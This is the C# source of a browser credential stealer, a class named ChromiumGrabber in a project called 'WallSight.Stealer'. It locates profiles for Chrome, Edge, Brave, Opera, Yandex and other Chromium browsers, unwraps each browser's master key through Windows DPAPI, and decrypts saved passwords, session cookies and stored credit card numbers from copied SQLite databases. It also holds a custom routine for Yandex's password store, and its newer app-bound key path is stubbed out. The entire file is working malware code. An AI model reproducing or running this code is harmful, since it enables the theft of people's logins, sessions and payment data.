using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using Microsoft.Data.Sqlite;
using Microsoft.Win32;

namespace WallSight.Stealer.Core;

public static class ChromiumGrabber
{
    private static readonly List<(string Name, string Path)> Browsers =
    [
        (
            "Yandex",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "Yandex\\YandexBrowser\\User Data"
            )
        ),
        (
            "Opera",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                "Opera Software\\Opera Stable"
            )
        ),
        (
            "OperaGX",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData),
                "Opera Software\\Opera GX Stable"
            )
        ),
        (
            "Vivaldi",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "Vivaldi\\User Data"
            )
        ),
        (
            "Chromium",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "Chromium\\User Data"
            )
        ),
        (
            "ComodoDragon",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "Comodo\\Dragon\\User Data"
            )
        ),
        (
            "CocCoc",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "CocCoc\\Browser\\User Data"
            )
        ),
        (
            "360Browser",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "360Browser\\Browser\\User Data"
            )
        ),
        (
            "Chrome",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "Google\\Chrome\\User Data"
            )
        ),
        (
            "Edge",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "Microsoft\\Edge\\User Data"
            )
        ),
        (
            "Brave",
            Path.Combine(
                Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData),
                "BraveSoftware\\Brave-Browser\\User Data"
            )
        ),
    ];

    public static void Extract()
    {
        var v20Browsers = new List<(string Name, string ProfilePath)>();

        foreach (var (name, profilePath) in Browsers)
        {
            try
            {
                string localStatePath = Path.Combine(profilePath, "Local State");
                if (!File.Exists(localStatePath))
                    continue;

                string? encryptedKeyB64 = ReadEncryptedKey(localStatePath);
                if (string.IsNullOrEmpty(encryptedKeyB64))
                    continue;

                byte[] encryptedKey = Convert.FromBase64String(encryptedKeyB64);
                string prefix = Encoding.ASCII.GetString(
                    encryptedKey,
                    0,
                    Math.Min(5, encryptedKey.Length)
                );

                if (prefix.StartsWith("DPAPI"))
                {
                    byte[] masterKey = DecryptMasterKeyV10(encryptedKey);
                    if (masterKey != null)
                        ProcessBrowserData(name, profilePath, masterKey);
                }
                else if (prefix.StartsWith("APPB"))
                {
                    v20Browsers.Add((name, profilePath));
                }
            }
            catch (Exception ex)
            {
                Collector.BrowserErrors.Add($"[{name}] {ex.Message}");
            }
        }

        foreach (var (name, profilePath) in v20Browsers)
        {
            try
            {
                string? exePath = FindBrowserExePath(name);
                if (string.IsNullOrEmpty(exePath))
                {
                    Collector.BrowserErrors.Add($"[{name}] EXE not found");
                    continue;
                }
                byte[] masterKey = GetMasterKeyV20(exePath, profilePath);
                if (masterKey != null)
                    ProcessBrowserData(name, profilePath, masterKey);
            }
            catch (Exception ex)
            {
                Collector.BrowserErrors.Add($"[{name}] v20: {ex.Message}");
            }
        }
    }

    private static string? ReadEncryptedKey(string localStatePath)
    {
        try
        {
            string json = File.ReadAllText(localStatePath);
            using JsonDocument doc = JsonDocument.Parse(json);
            JsonElement root = doc.RootElement;
            if (!root.TryGetProperty("os_crypt", out JsonElement osCrypt))
                return null;
            if (osCrypt.TryGetProperty("app_bound_encrypted_key", out JsonElement appBound))
                return appBound.GetString();
            if (osCrypt.TryGetProperty("encrypted_key", out JsonElement encKey))
                return encKey.GetString();
            return null;
        }
        catch
        {
            return null;
        }
    }

    private static byte[] DecryptMasterKeyV10(byte[] encryptedKey)
    {
        byte[] keyBlob = new byte[encryptedKey.Length - 5];
        Array.Copy(encryptedKey, 5, keyBlob, 0, keyBlob.Length);
        return ProtectedData.Unprotect(keyBlob, null, DataProtectionScope.CurrentUser);
    }

    private static byte[] GetMasterKeyV20(string exePath, string profilePath) => null!;

    private static void ProcessBrowserData(string name, string profilePath, byte[] masterKey)
    {
        var dbFiles = new List<string>();
        try
        {
            dbFiles.AddRange(
                Directory.GetFiles(profilePath, "Login Data", SearchOption.AllDirectories)
            );
            dbFiles.AddRange(
                Directory.GetFiles(profilePath, "Ya Passman Data", SearchOption.AllDirectories)
            );
            dbFiles.AddRange(
                Directory.GetFiles(profilePath, "Cookies", SearchOption.AllDirectories)
            );
            dbFiles.AddRange(
                Directory.GetFiles(profilePath, "Web Data", SearchOption.AllDirectories)
            );
        }
        catch (Exception ex)
        {
            Collector.BrowserErrors.Add($"[{name}] Scan error: {ex.Message}");
            return;
        }

        foreach (var filePath in dbFiles.Distinct())
        {
            string dbType = Path.GetFileName(filePath);
            try
            {
                if (dbType == "Ya Passman Data" && name == "Yandex")
                    ProcessYandexPasswords(name, filePath, masterKey);
                else
                    ProcessDatabaseFile(name, filePath, dbType, masterKey);
            }
            catch (Exception ex)
            {
                Collector.BrowserErrors.Add($"[{name}] {dbType}: {ex.Message}");
            }
        }
    }

    private static void ProcessYandexPasswords(string browserName, string dbPath, byte[] masterKey)
    {
        string tempDb = Path.Combine(Path.GetTempPath(), $"{Guid.NewGuid():N}_YaPassman");
        try
        {
            using var src = File.Open(
                dbPath,
                FileMode.Open,
                FileAccess.Read,
                FileShare.ReadWrite | FileShare.Delete
            );
            using var dst = File.Create(tempDb);
            src.CopyTo(dst);
        }
        catch (Exception ex)
        {
            Collector.BrowserErrors.Add(
                $"[{browserName}] Cannot copy Ya Passman Data: {ex.Message}"
            );
            return;
        }

        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb};Mode=ReadOnly");
            conn.Open();

            using var checkCmd = conn.CreateCommand();
            checkCmd.CommandText = "SELECT sealed_key FROM active_keys";
            var sealedK = checkCmd.ExecuteScalar() as string;
            if (!string.IsNullOrEmpty(sealedK))
            {
                Collector.BrowserErrors.Add(
                    $"[{browserName}] Yandex master password set, skipping."
                );
                return;
            }

            byte[]? dataKey = null;
            using var keyCmd = conn.CreateCommand();
            keyCmd.CommandText = "SELECT value FROM meta WHERE key = 'local_encryptor_data'";
            if (keyCmd.ExecuteScalar() is byte[] blob)
            {
                dataKey = DecryptYandexIntermediateKey(blob, masterKey);
                if (dataKey == null || dataKey.Length != 32)
                {
                    Collector.BrowserErrors.Add(
                        $"[{browserName}] Failed to derive Yandex data key."
                    );
                    return;
                }
            }
            else
            {
                Collector.BrowserErrors.Add($"[{browserName}] local_encryptor_data not found.");
                return;
            }

            using var cmd = conn.CreateCommand();
            cmd.CommandText =
                @"
                SELECT origin_url, username_element, username_value, password_element, signon_realm, password_value, encryption_key_id
                FROM logins";
            using var reader = cmd.ExecuteReader();
            while (reader.Read())
            {
                try
                {
                    string originUrl = reader.GetString(0);
                    string usernameElem = reader.GetString(1);
                    string usernameVal = reader.GetString(2);
                    string passwordElem = reader.GetString(3);
                    string signonRealm = reader.GetString(4);
                    byte[] encrypted = (byte[])reader.GetValue(5);
                    string? encryptionKeyId = reader.IsDBNull(6) ? null : reader.GetString(6);

                    var aadOptions = new List<byte[]>
                    {
                        ComputeYandexLoginAAD(
                            originUrl,
                            usernameElem,
                            usernameVal,
                            passwordElem,
                            signonRealm
                        ),
                        ComputeYandexLoginAAD(
                            "",
                            usernameElem,
                            usernameVal,
                            passwordElem,
                            signonRealm
                        ),
                        ComputeSha1Hash(Encoding.UTF8.GetBytes(signonRealm)),
                    };

                    if (!string.IsNullOrEmpty(encryptionKeyId))
                    {
                        byte[] keyIdBytes = Encoding.UTF8.GetBytes(encryptionKeyId);
                        var baseAad = ComputeYandexLoginAAD(
                            originUrl,
                            usernameElem,
                            usernameVal,
                            passwordElem,
                            signonRealm
                        );
                        var combined = new byte[baseAad.Length + keyIdBytes.Length];
                        Array.Copy(baseAad, 0, combined, 0, baseAad.Length);
                        Array.Copy(keyIdBytes, 0, combined, baseAad.Length, keyIdBytes.Length);
                        aadOptions.Add(combined);
                        aadOptions.Add(ComputeSha1Hash(keyIdBytes));
                    }

                    foreach (var aad in aadOptions)
                    {
                        string? password = DecryptValueWithAAD(encrypted, dataKey, aad);
                        if (password != null)
                        {
                            Collector.BrowserPasswords.Add(
                                new BrowserPassword(originUrl, usernameVal, password)
                            );
                            break;
                        }
                    }
                }
                catch (Exception ex)
                {
                    Collector.BrowserErrors.Add($"[{browserName}] Row error: {ex.Message}");
                }
            }
        }
        catch (Exception ex)
        {
            Collector.BrowserErrors.Add(
                $"[{browserName}] Ya Passman Data read error: {ex.Message}"
            );
        }
        finally
        {
            try
            {
                File.Delete(tempDb);
            }
            catch { }
        }
    }

    private static byte[] ComputeSha1Hash(byte[] data)
    {
        using var sha1 = SHA1.Create();
        return sha1.ComputeHash(data);
    }

    private static string? DecryptValueWithAAD(byte[] encrypted, byte[] key, byte[] aad)
    {
        if (encrypted == null || encrypted.Length < 28)
            return null;

        foreach (int offset in new[] { 0, 3 })
        {
            try
            {
                if (offset == 3)
                {
                    if (
                        encrypted.Length < 3
                        || encrypted[0] != 0x76
                        || encrypted[1] != 0x31
                        || (encrypted[2] != 0x30 && encrypted[2] != 0x31)
                    )
                        continue;
                }

                if (encrypted.Length < offset + 12 + 16)
                    continue;

                byte[] nonce = new byte[12];
                Array.Copy(encrypted, offset, nonce, 0, 12);
                byte[] tag = new byte[16];
                Array.Copy(encrypted, encrypted.Length - 16, tag, 0, 16);
                int cipherLen = encrypted.Length - offset - 12 - 16;
                if (cipherLen <= 0)
                    continue;
                byte[] ciphertext = new byte[cipherLen];
                Array.Copy(encrypted, offset + 12, ciphertext, 0, cipherLen);

                byte[] plain = new byte[cipherLen];
                using var aes = new AesGcm(key, 16);
                aes.Decrypt(nonce, ciphertext, tag, plain, aad);
                return Encoding.UTF8.GetString(plain);
            }
            catch { }
        }
        return null;
    }

    private static byte[]? DecryptYandexIntermediateKey(byte[] encrypted, byte[] masterKey)
    {
        byte[] prefix = Encoding.ASCII.GetBytes("v10");
        int idx = IndexOf(encrypted, prefix);
        if (idx < 0)
        {
            Collector.BrowserErrors.Add("Yandex: v10 marker not found in local_encryptor_data");
            return null;
        }

        int start = idx + prefix.Length;
        const int blobLen = 96;
        if (encrypted.Length < start + blobLen)
        {
            Collector.BrowserErrors.Add("Yandex: encrypted intermediate key truncated");
            return null;
        }
        byte[] encryptedBlock = new byte[blobLen];
        Array.Copy(encrypted, start, encryptedBlock, 0, blobLen);

        byte[]? plaintext = DecryptAesGcmNoAad(encryptedBlock, masterKey);
        if (plaintext == null)
        {
            Collector.BrowserErrors.Add("Yandex: AES-GCM decryption failed for intermediate key");
            return null;
        }

        byte[] expectedSig = { 0x08, 0x01, 0x12, 0x20 };
        if (
            plaintext.Length < expectedSig.Length
            || !plaintext.Take(expectedSig.Length).SequenceEqual(expectedSig)
        )
        {
            Collector.BrowserErrors.Add("Yandex: invalid protobuf signature on decrypted key");
            return null;
        }

        int keyStart = expectedSig.Length;
        if (plaintext.Length < keyStart + 32)
        {
            Collector.BrowserErrors.Add("Yandex: decrypted intermediate key shorter than 32 bytes");
            return null;
        }
        byte[] dataKey = new byte[32];
        Array.Copy(plaintext, keyStart, dataKey, 0, 32);
        return dataKey;
    }

    private static int IndexOf(byte[] source, byte[] pattern)
    {
        if (pattern.Length == 0)
            return 0;
        int max = source.Length - pattern.Length;
        for (int i = 0; i <= max; i++)
        {
            bool found = true;
            for (int j = 0; j < pattern.Length; j++)
            {
                if (source[i + j] != pattern[j])
                {
                    found = false;
                    break;
                }
            }
            if (found)
                return i;
        }
        return -1;
    }

    private static byte[]? DecryptAesGcmNoAad(byte[] encryptedBlock, byte[] key)
    {
        try
        {
            const int nonceSize = 12;
            const int tagSize = 16;
            if (encryptedBlock.Length != nonceSize + 68 + tagSize)
                return null;

            byte[] nonce = new byte[nonceSize];
            Array.Copy(encryptedBlock, 0, nonce, 0, nonceSize);
            byte[] tag = new byte[tagSize];
            Array.Copy(encryptedBlock, encryptedBlock.Length - tagSize, tag, 0, tagSize);
            int cipherLen = encryptedBlock.Length - nonceSize - tagSize;
            byte[] ciphertext = new byte[cipherLen];
            Array.Copy(encryptedBlock, nonceSize, ciphertext, 0, cipherLen);

            byte[] plain = new byte[cipherLen];
            using var aes = new AesGcm(key, tagSize);
            aes.Decrypt(nonce, ciphertext, tag, plain);
            return plain;
        }
        catch
        {
            return null;
        }
    }

    private static byte[] ComputeYandexLoginAAD(
        string originUrl,
        string usernameElement,
        string usernameValue,
        string passwordElement,
        string signonRealm
    )
    {
        using var ms = new MemoryStream();
        using var writer = new BinaryWriter(ms);
        byte[] urlBytes = Encoding.UTF8.GetBytes(originUrl);
        byte[] uElemBytes = Encoding.UTF8.GetBytes(usernameElement);
        byte[] uValBytes = Encoding.UTF8.GetBytes(usernameValue);
        byte[] pElemBytes = Encoding.UTF8.GetBytes(passwordElement);
        byte[] realmBytes = Encoding.UTF8.GetBytes(signonRealm);

        writer.Write(urlBytes);
        writer.Write((byte)0);
        writer.Write(uElemBytes);
        writer.Write((byte)0);
        writer.Write(uValBytes);
        writer.Write((byte)0);
        writer.Write(pElemBytes);
        writer.Write((byte)0);
        writer.Write(realmBytes);

        byte[] data = ms.ToArray();
        using var sha1 = SHA1.Create();
        return sha1.ComputeHash(data);
    }

    private static void ProcessDatabaseFile(
        string name,
        string dbPath,
        string dbType,
        byte[] masterKey
    )
    {
        string tempDb = Path.Combine(
            Path.GetTempPath(),
            $"{Guid.NewGuid():N}_{dbType.Replace(" ", "_")}"
        );
        try
        {
            using var src = File.Open(
                dbPath,
                FileMode.Open,
                FileAccess.Read,
                FileShare.ReadWrite | FileShare.Delete
            );
            using var dst = File.Create(tempDb);
            src.CopyTo(dst);
        }
        catch (Exception ex)
        {
            Collector.BrowserErrors.Add($"[{name}] Cannot copy {dbType}: {ex.Message}");
            return;
        }

        try
        {
            using var conn = new SqliteConnection($"Data Source={tempDb};Mode=ReadOnly");
            conn.Open();

            if (dbType == "Login Data" || dbType == "Ya Passman Data")
            {
                using var cmd = conn.CreateCommand();
                cmd.CommandText = "SELECT action_url, username_value, password_value FROM logins";
                using var reader = cmd.ExecuteReader();
                while (reader.Read())
                {
                    try
                    {
                        string url = reader.GetString(0);
                        string username = reader.GetString(1);
                        byte[] encrypted = (byte[])reader.GetValue(2);
                        string? password = DecryptValue(encrypted, masterKey);
                        if (password != null)
                            Collector.BrowserPasswords.Add(
                                new BrowserPassword(url, username, password)
                            );
                    }
                    catch { }
                }
            }
            else if (dbType == "Cookies")
            {
                using var cmd = conn.CreateCommand();
                cmd.CommandText =
                    "SELECT host_key, name, encrypted_value, path, expires_utc FROM cookies";
                using var reader = cmd.ExecuteReader();
                while (reader.Read())
                {
                    try
                    {
                        string domain = reader.GetString(0);
                        string cookieName = reader.GetString(1);
                        byte[] encrypted = (byte[])reader.GetValue(2);
                        string? value = DecryptValue(encrypted, masterKey);
                        if (value != null)
                        {
                            Collector.BrowserCookies.Add(
                                new BrowserCookie(
                                    domain,
                                    cookieName,
                                    value,
                                    reader.GetString(3),
                                    DateTime.FromFileTimeUtc(reader.GetInt64(4))
                                )
                            );
                        }
                    }
                    catch { }
                }
            }
            else if (dbType == "Web Data")
            {
                using var cmd = conn.CreateCommand();
                cmd.CommandText =
                    "SELECT name_on_card, expiration_month, expiration_year, card_number_encrypted FROM credit_cards";
                using var reader = cmd.ExecuteReader();
                while (reader.Read())
                {
                    try
                    {
                        string nameOnCard = reader.GetString(0);
                        string expMonth = reader.GetString(1);
                        string expYear = reader.GetString(2);
                        byte[] encrypted = (byte[])reader.GetValue(3);
                        string? cardNumber = DecryptValue(encrypted, masterKey);
                        if (cardNumber != null)
                            Collector.BrowserCreditCards.Add(
                                new BrowserCreditCard(nameOnCard, cardNumber, expMonth, expYear)
                            );
                    }
                    catch { }
                }
            }
        }
        catch (Exception ex)
        {
            Collector.BrowserErrors.Add($"[{name}] {dbType} read error: {ex.Message}");
        }
        finally
        {
            try
            {
                File.Delete(tempDb);
            }
            catch { }
        }
    }

    private static string? DecryptValue(byte[] encrypted, byte[] key)
    {
        if (encrypted == null || encrypted.Length < 28)
            return null;

        try
        {
            int offset = 0;
            if (
                encrypted.Length >= 3
                && encrypted[0] == 0x76
                && encrypted[1] == 0x31
                && (encrypted[2] == 0x30 || encrypted[2] == 0x31)
            )
                offset = 3;

            if (encrypted.Length < offset + 12 + 16)
                return null;

            byte[] nonce = new byte[12];
            Array.Copy(encrypted, offset, nonce, 0, 12);
            byte[] tag = new byte[16];
            Array.Copy(encrypted, encrypted.Length - 16, tag, 0, 16);
            int cipherLen = encrypted.Length - offset - 12 - 16;
            if (cipherLen <= 0)
                return null;
            byte[] ciphertext = new byte[cipherLen];
            Array.Copy(encrypted, offset + 12, ciphertext, 0, cipherLen);

            byte[] plain = new byte[cipherLen];
            using var aes = new AesGcm(key, 16);
            aes.Decrypt(nonce, ciphertext, tag, plain);
            return Encoding.UTF8.GetString(plain);
        }
        catch
        {
            return null;
        }
    }

    private static string? FindBrowserExePath(string browserName)
    {
        var exeMap = new Dictionary<string, string>
        {
            { "Chrome", "chrome.exe" },
            { "Edge", "msedge.exe" },
            { "Brave", "brave.exe" },
        };
        if (!exeMap.TryGetValue(browserName, out string? exeName))
            return null;

        try
        {
            string keyPath = $@"SOFTWARE\Microsoft\Windows\CurrentVersion\App Paths\{exeName}";
            using var key = Registry.LocalMachine.OpenSubKey(keyPath);
            if (key != null)
            {
                string? fullPath = key.GetValue("")?.ToString();
                if (!string.IsNullOrEmpty(fullPath) && File.Exists(fullPath))
                    return fullPath;
            }
            return null;
        }
        catch
        {
            return null;
        }
    }
}
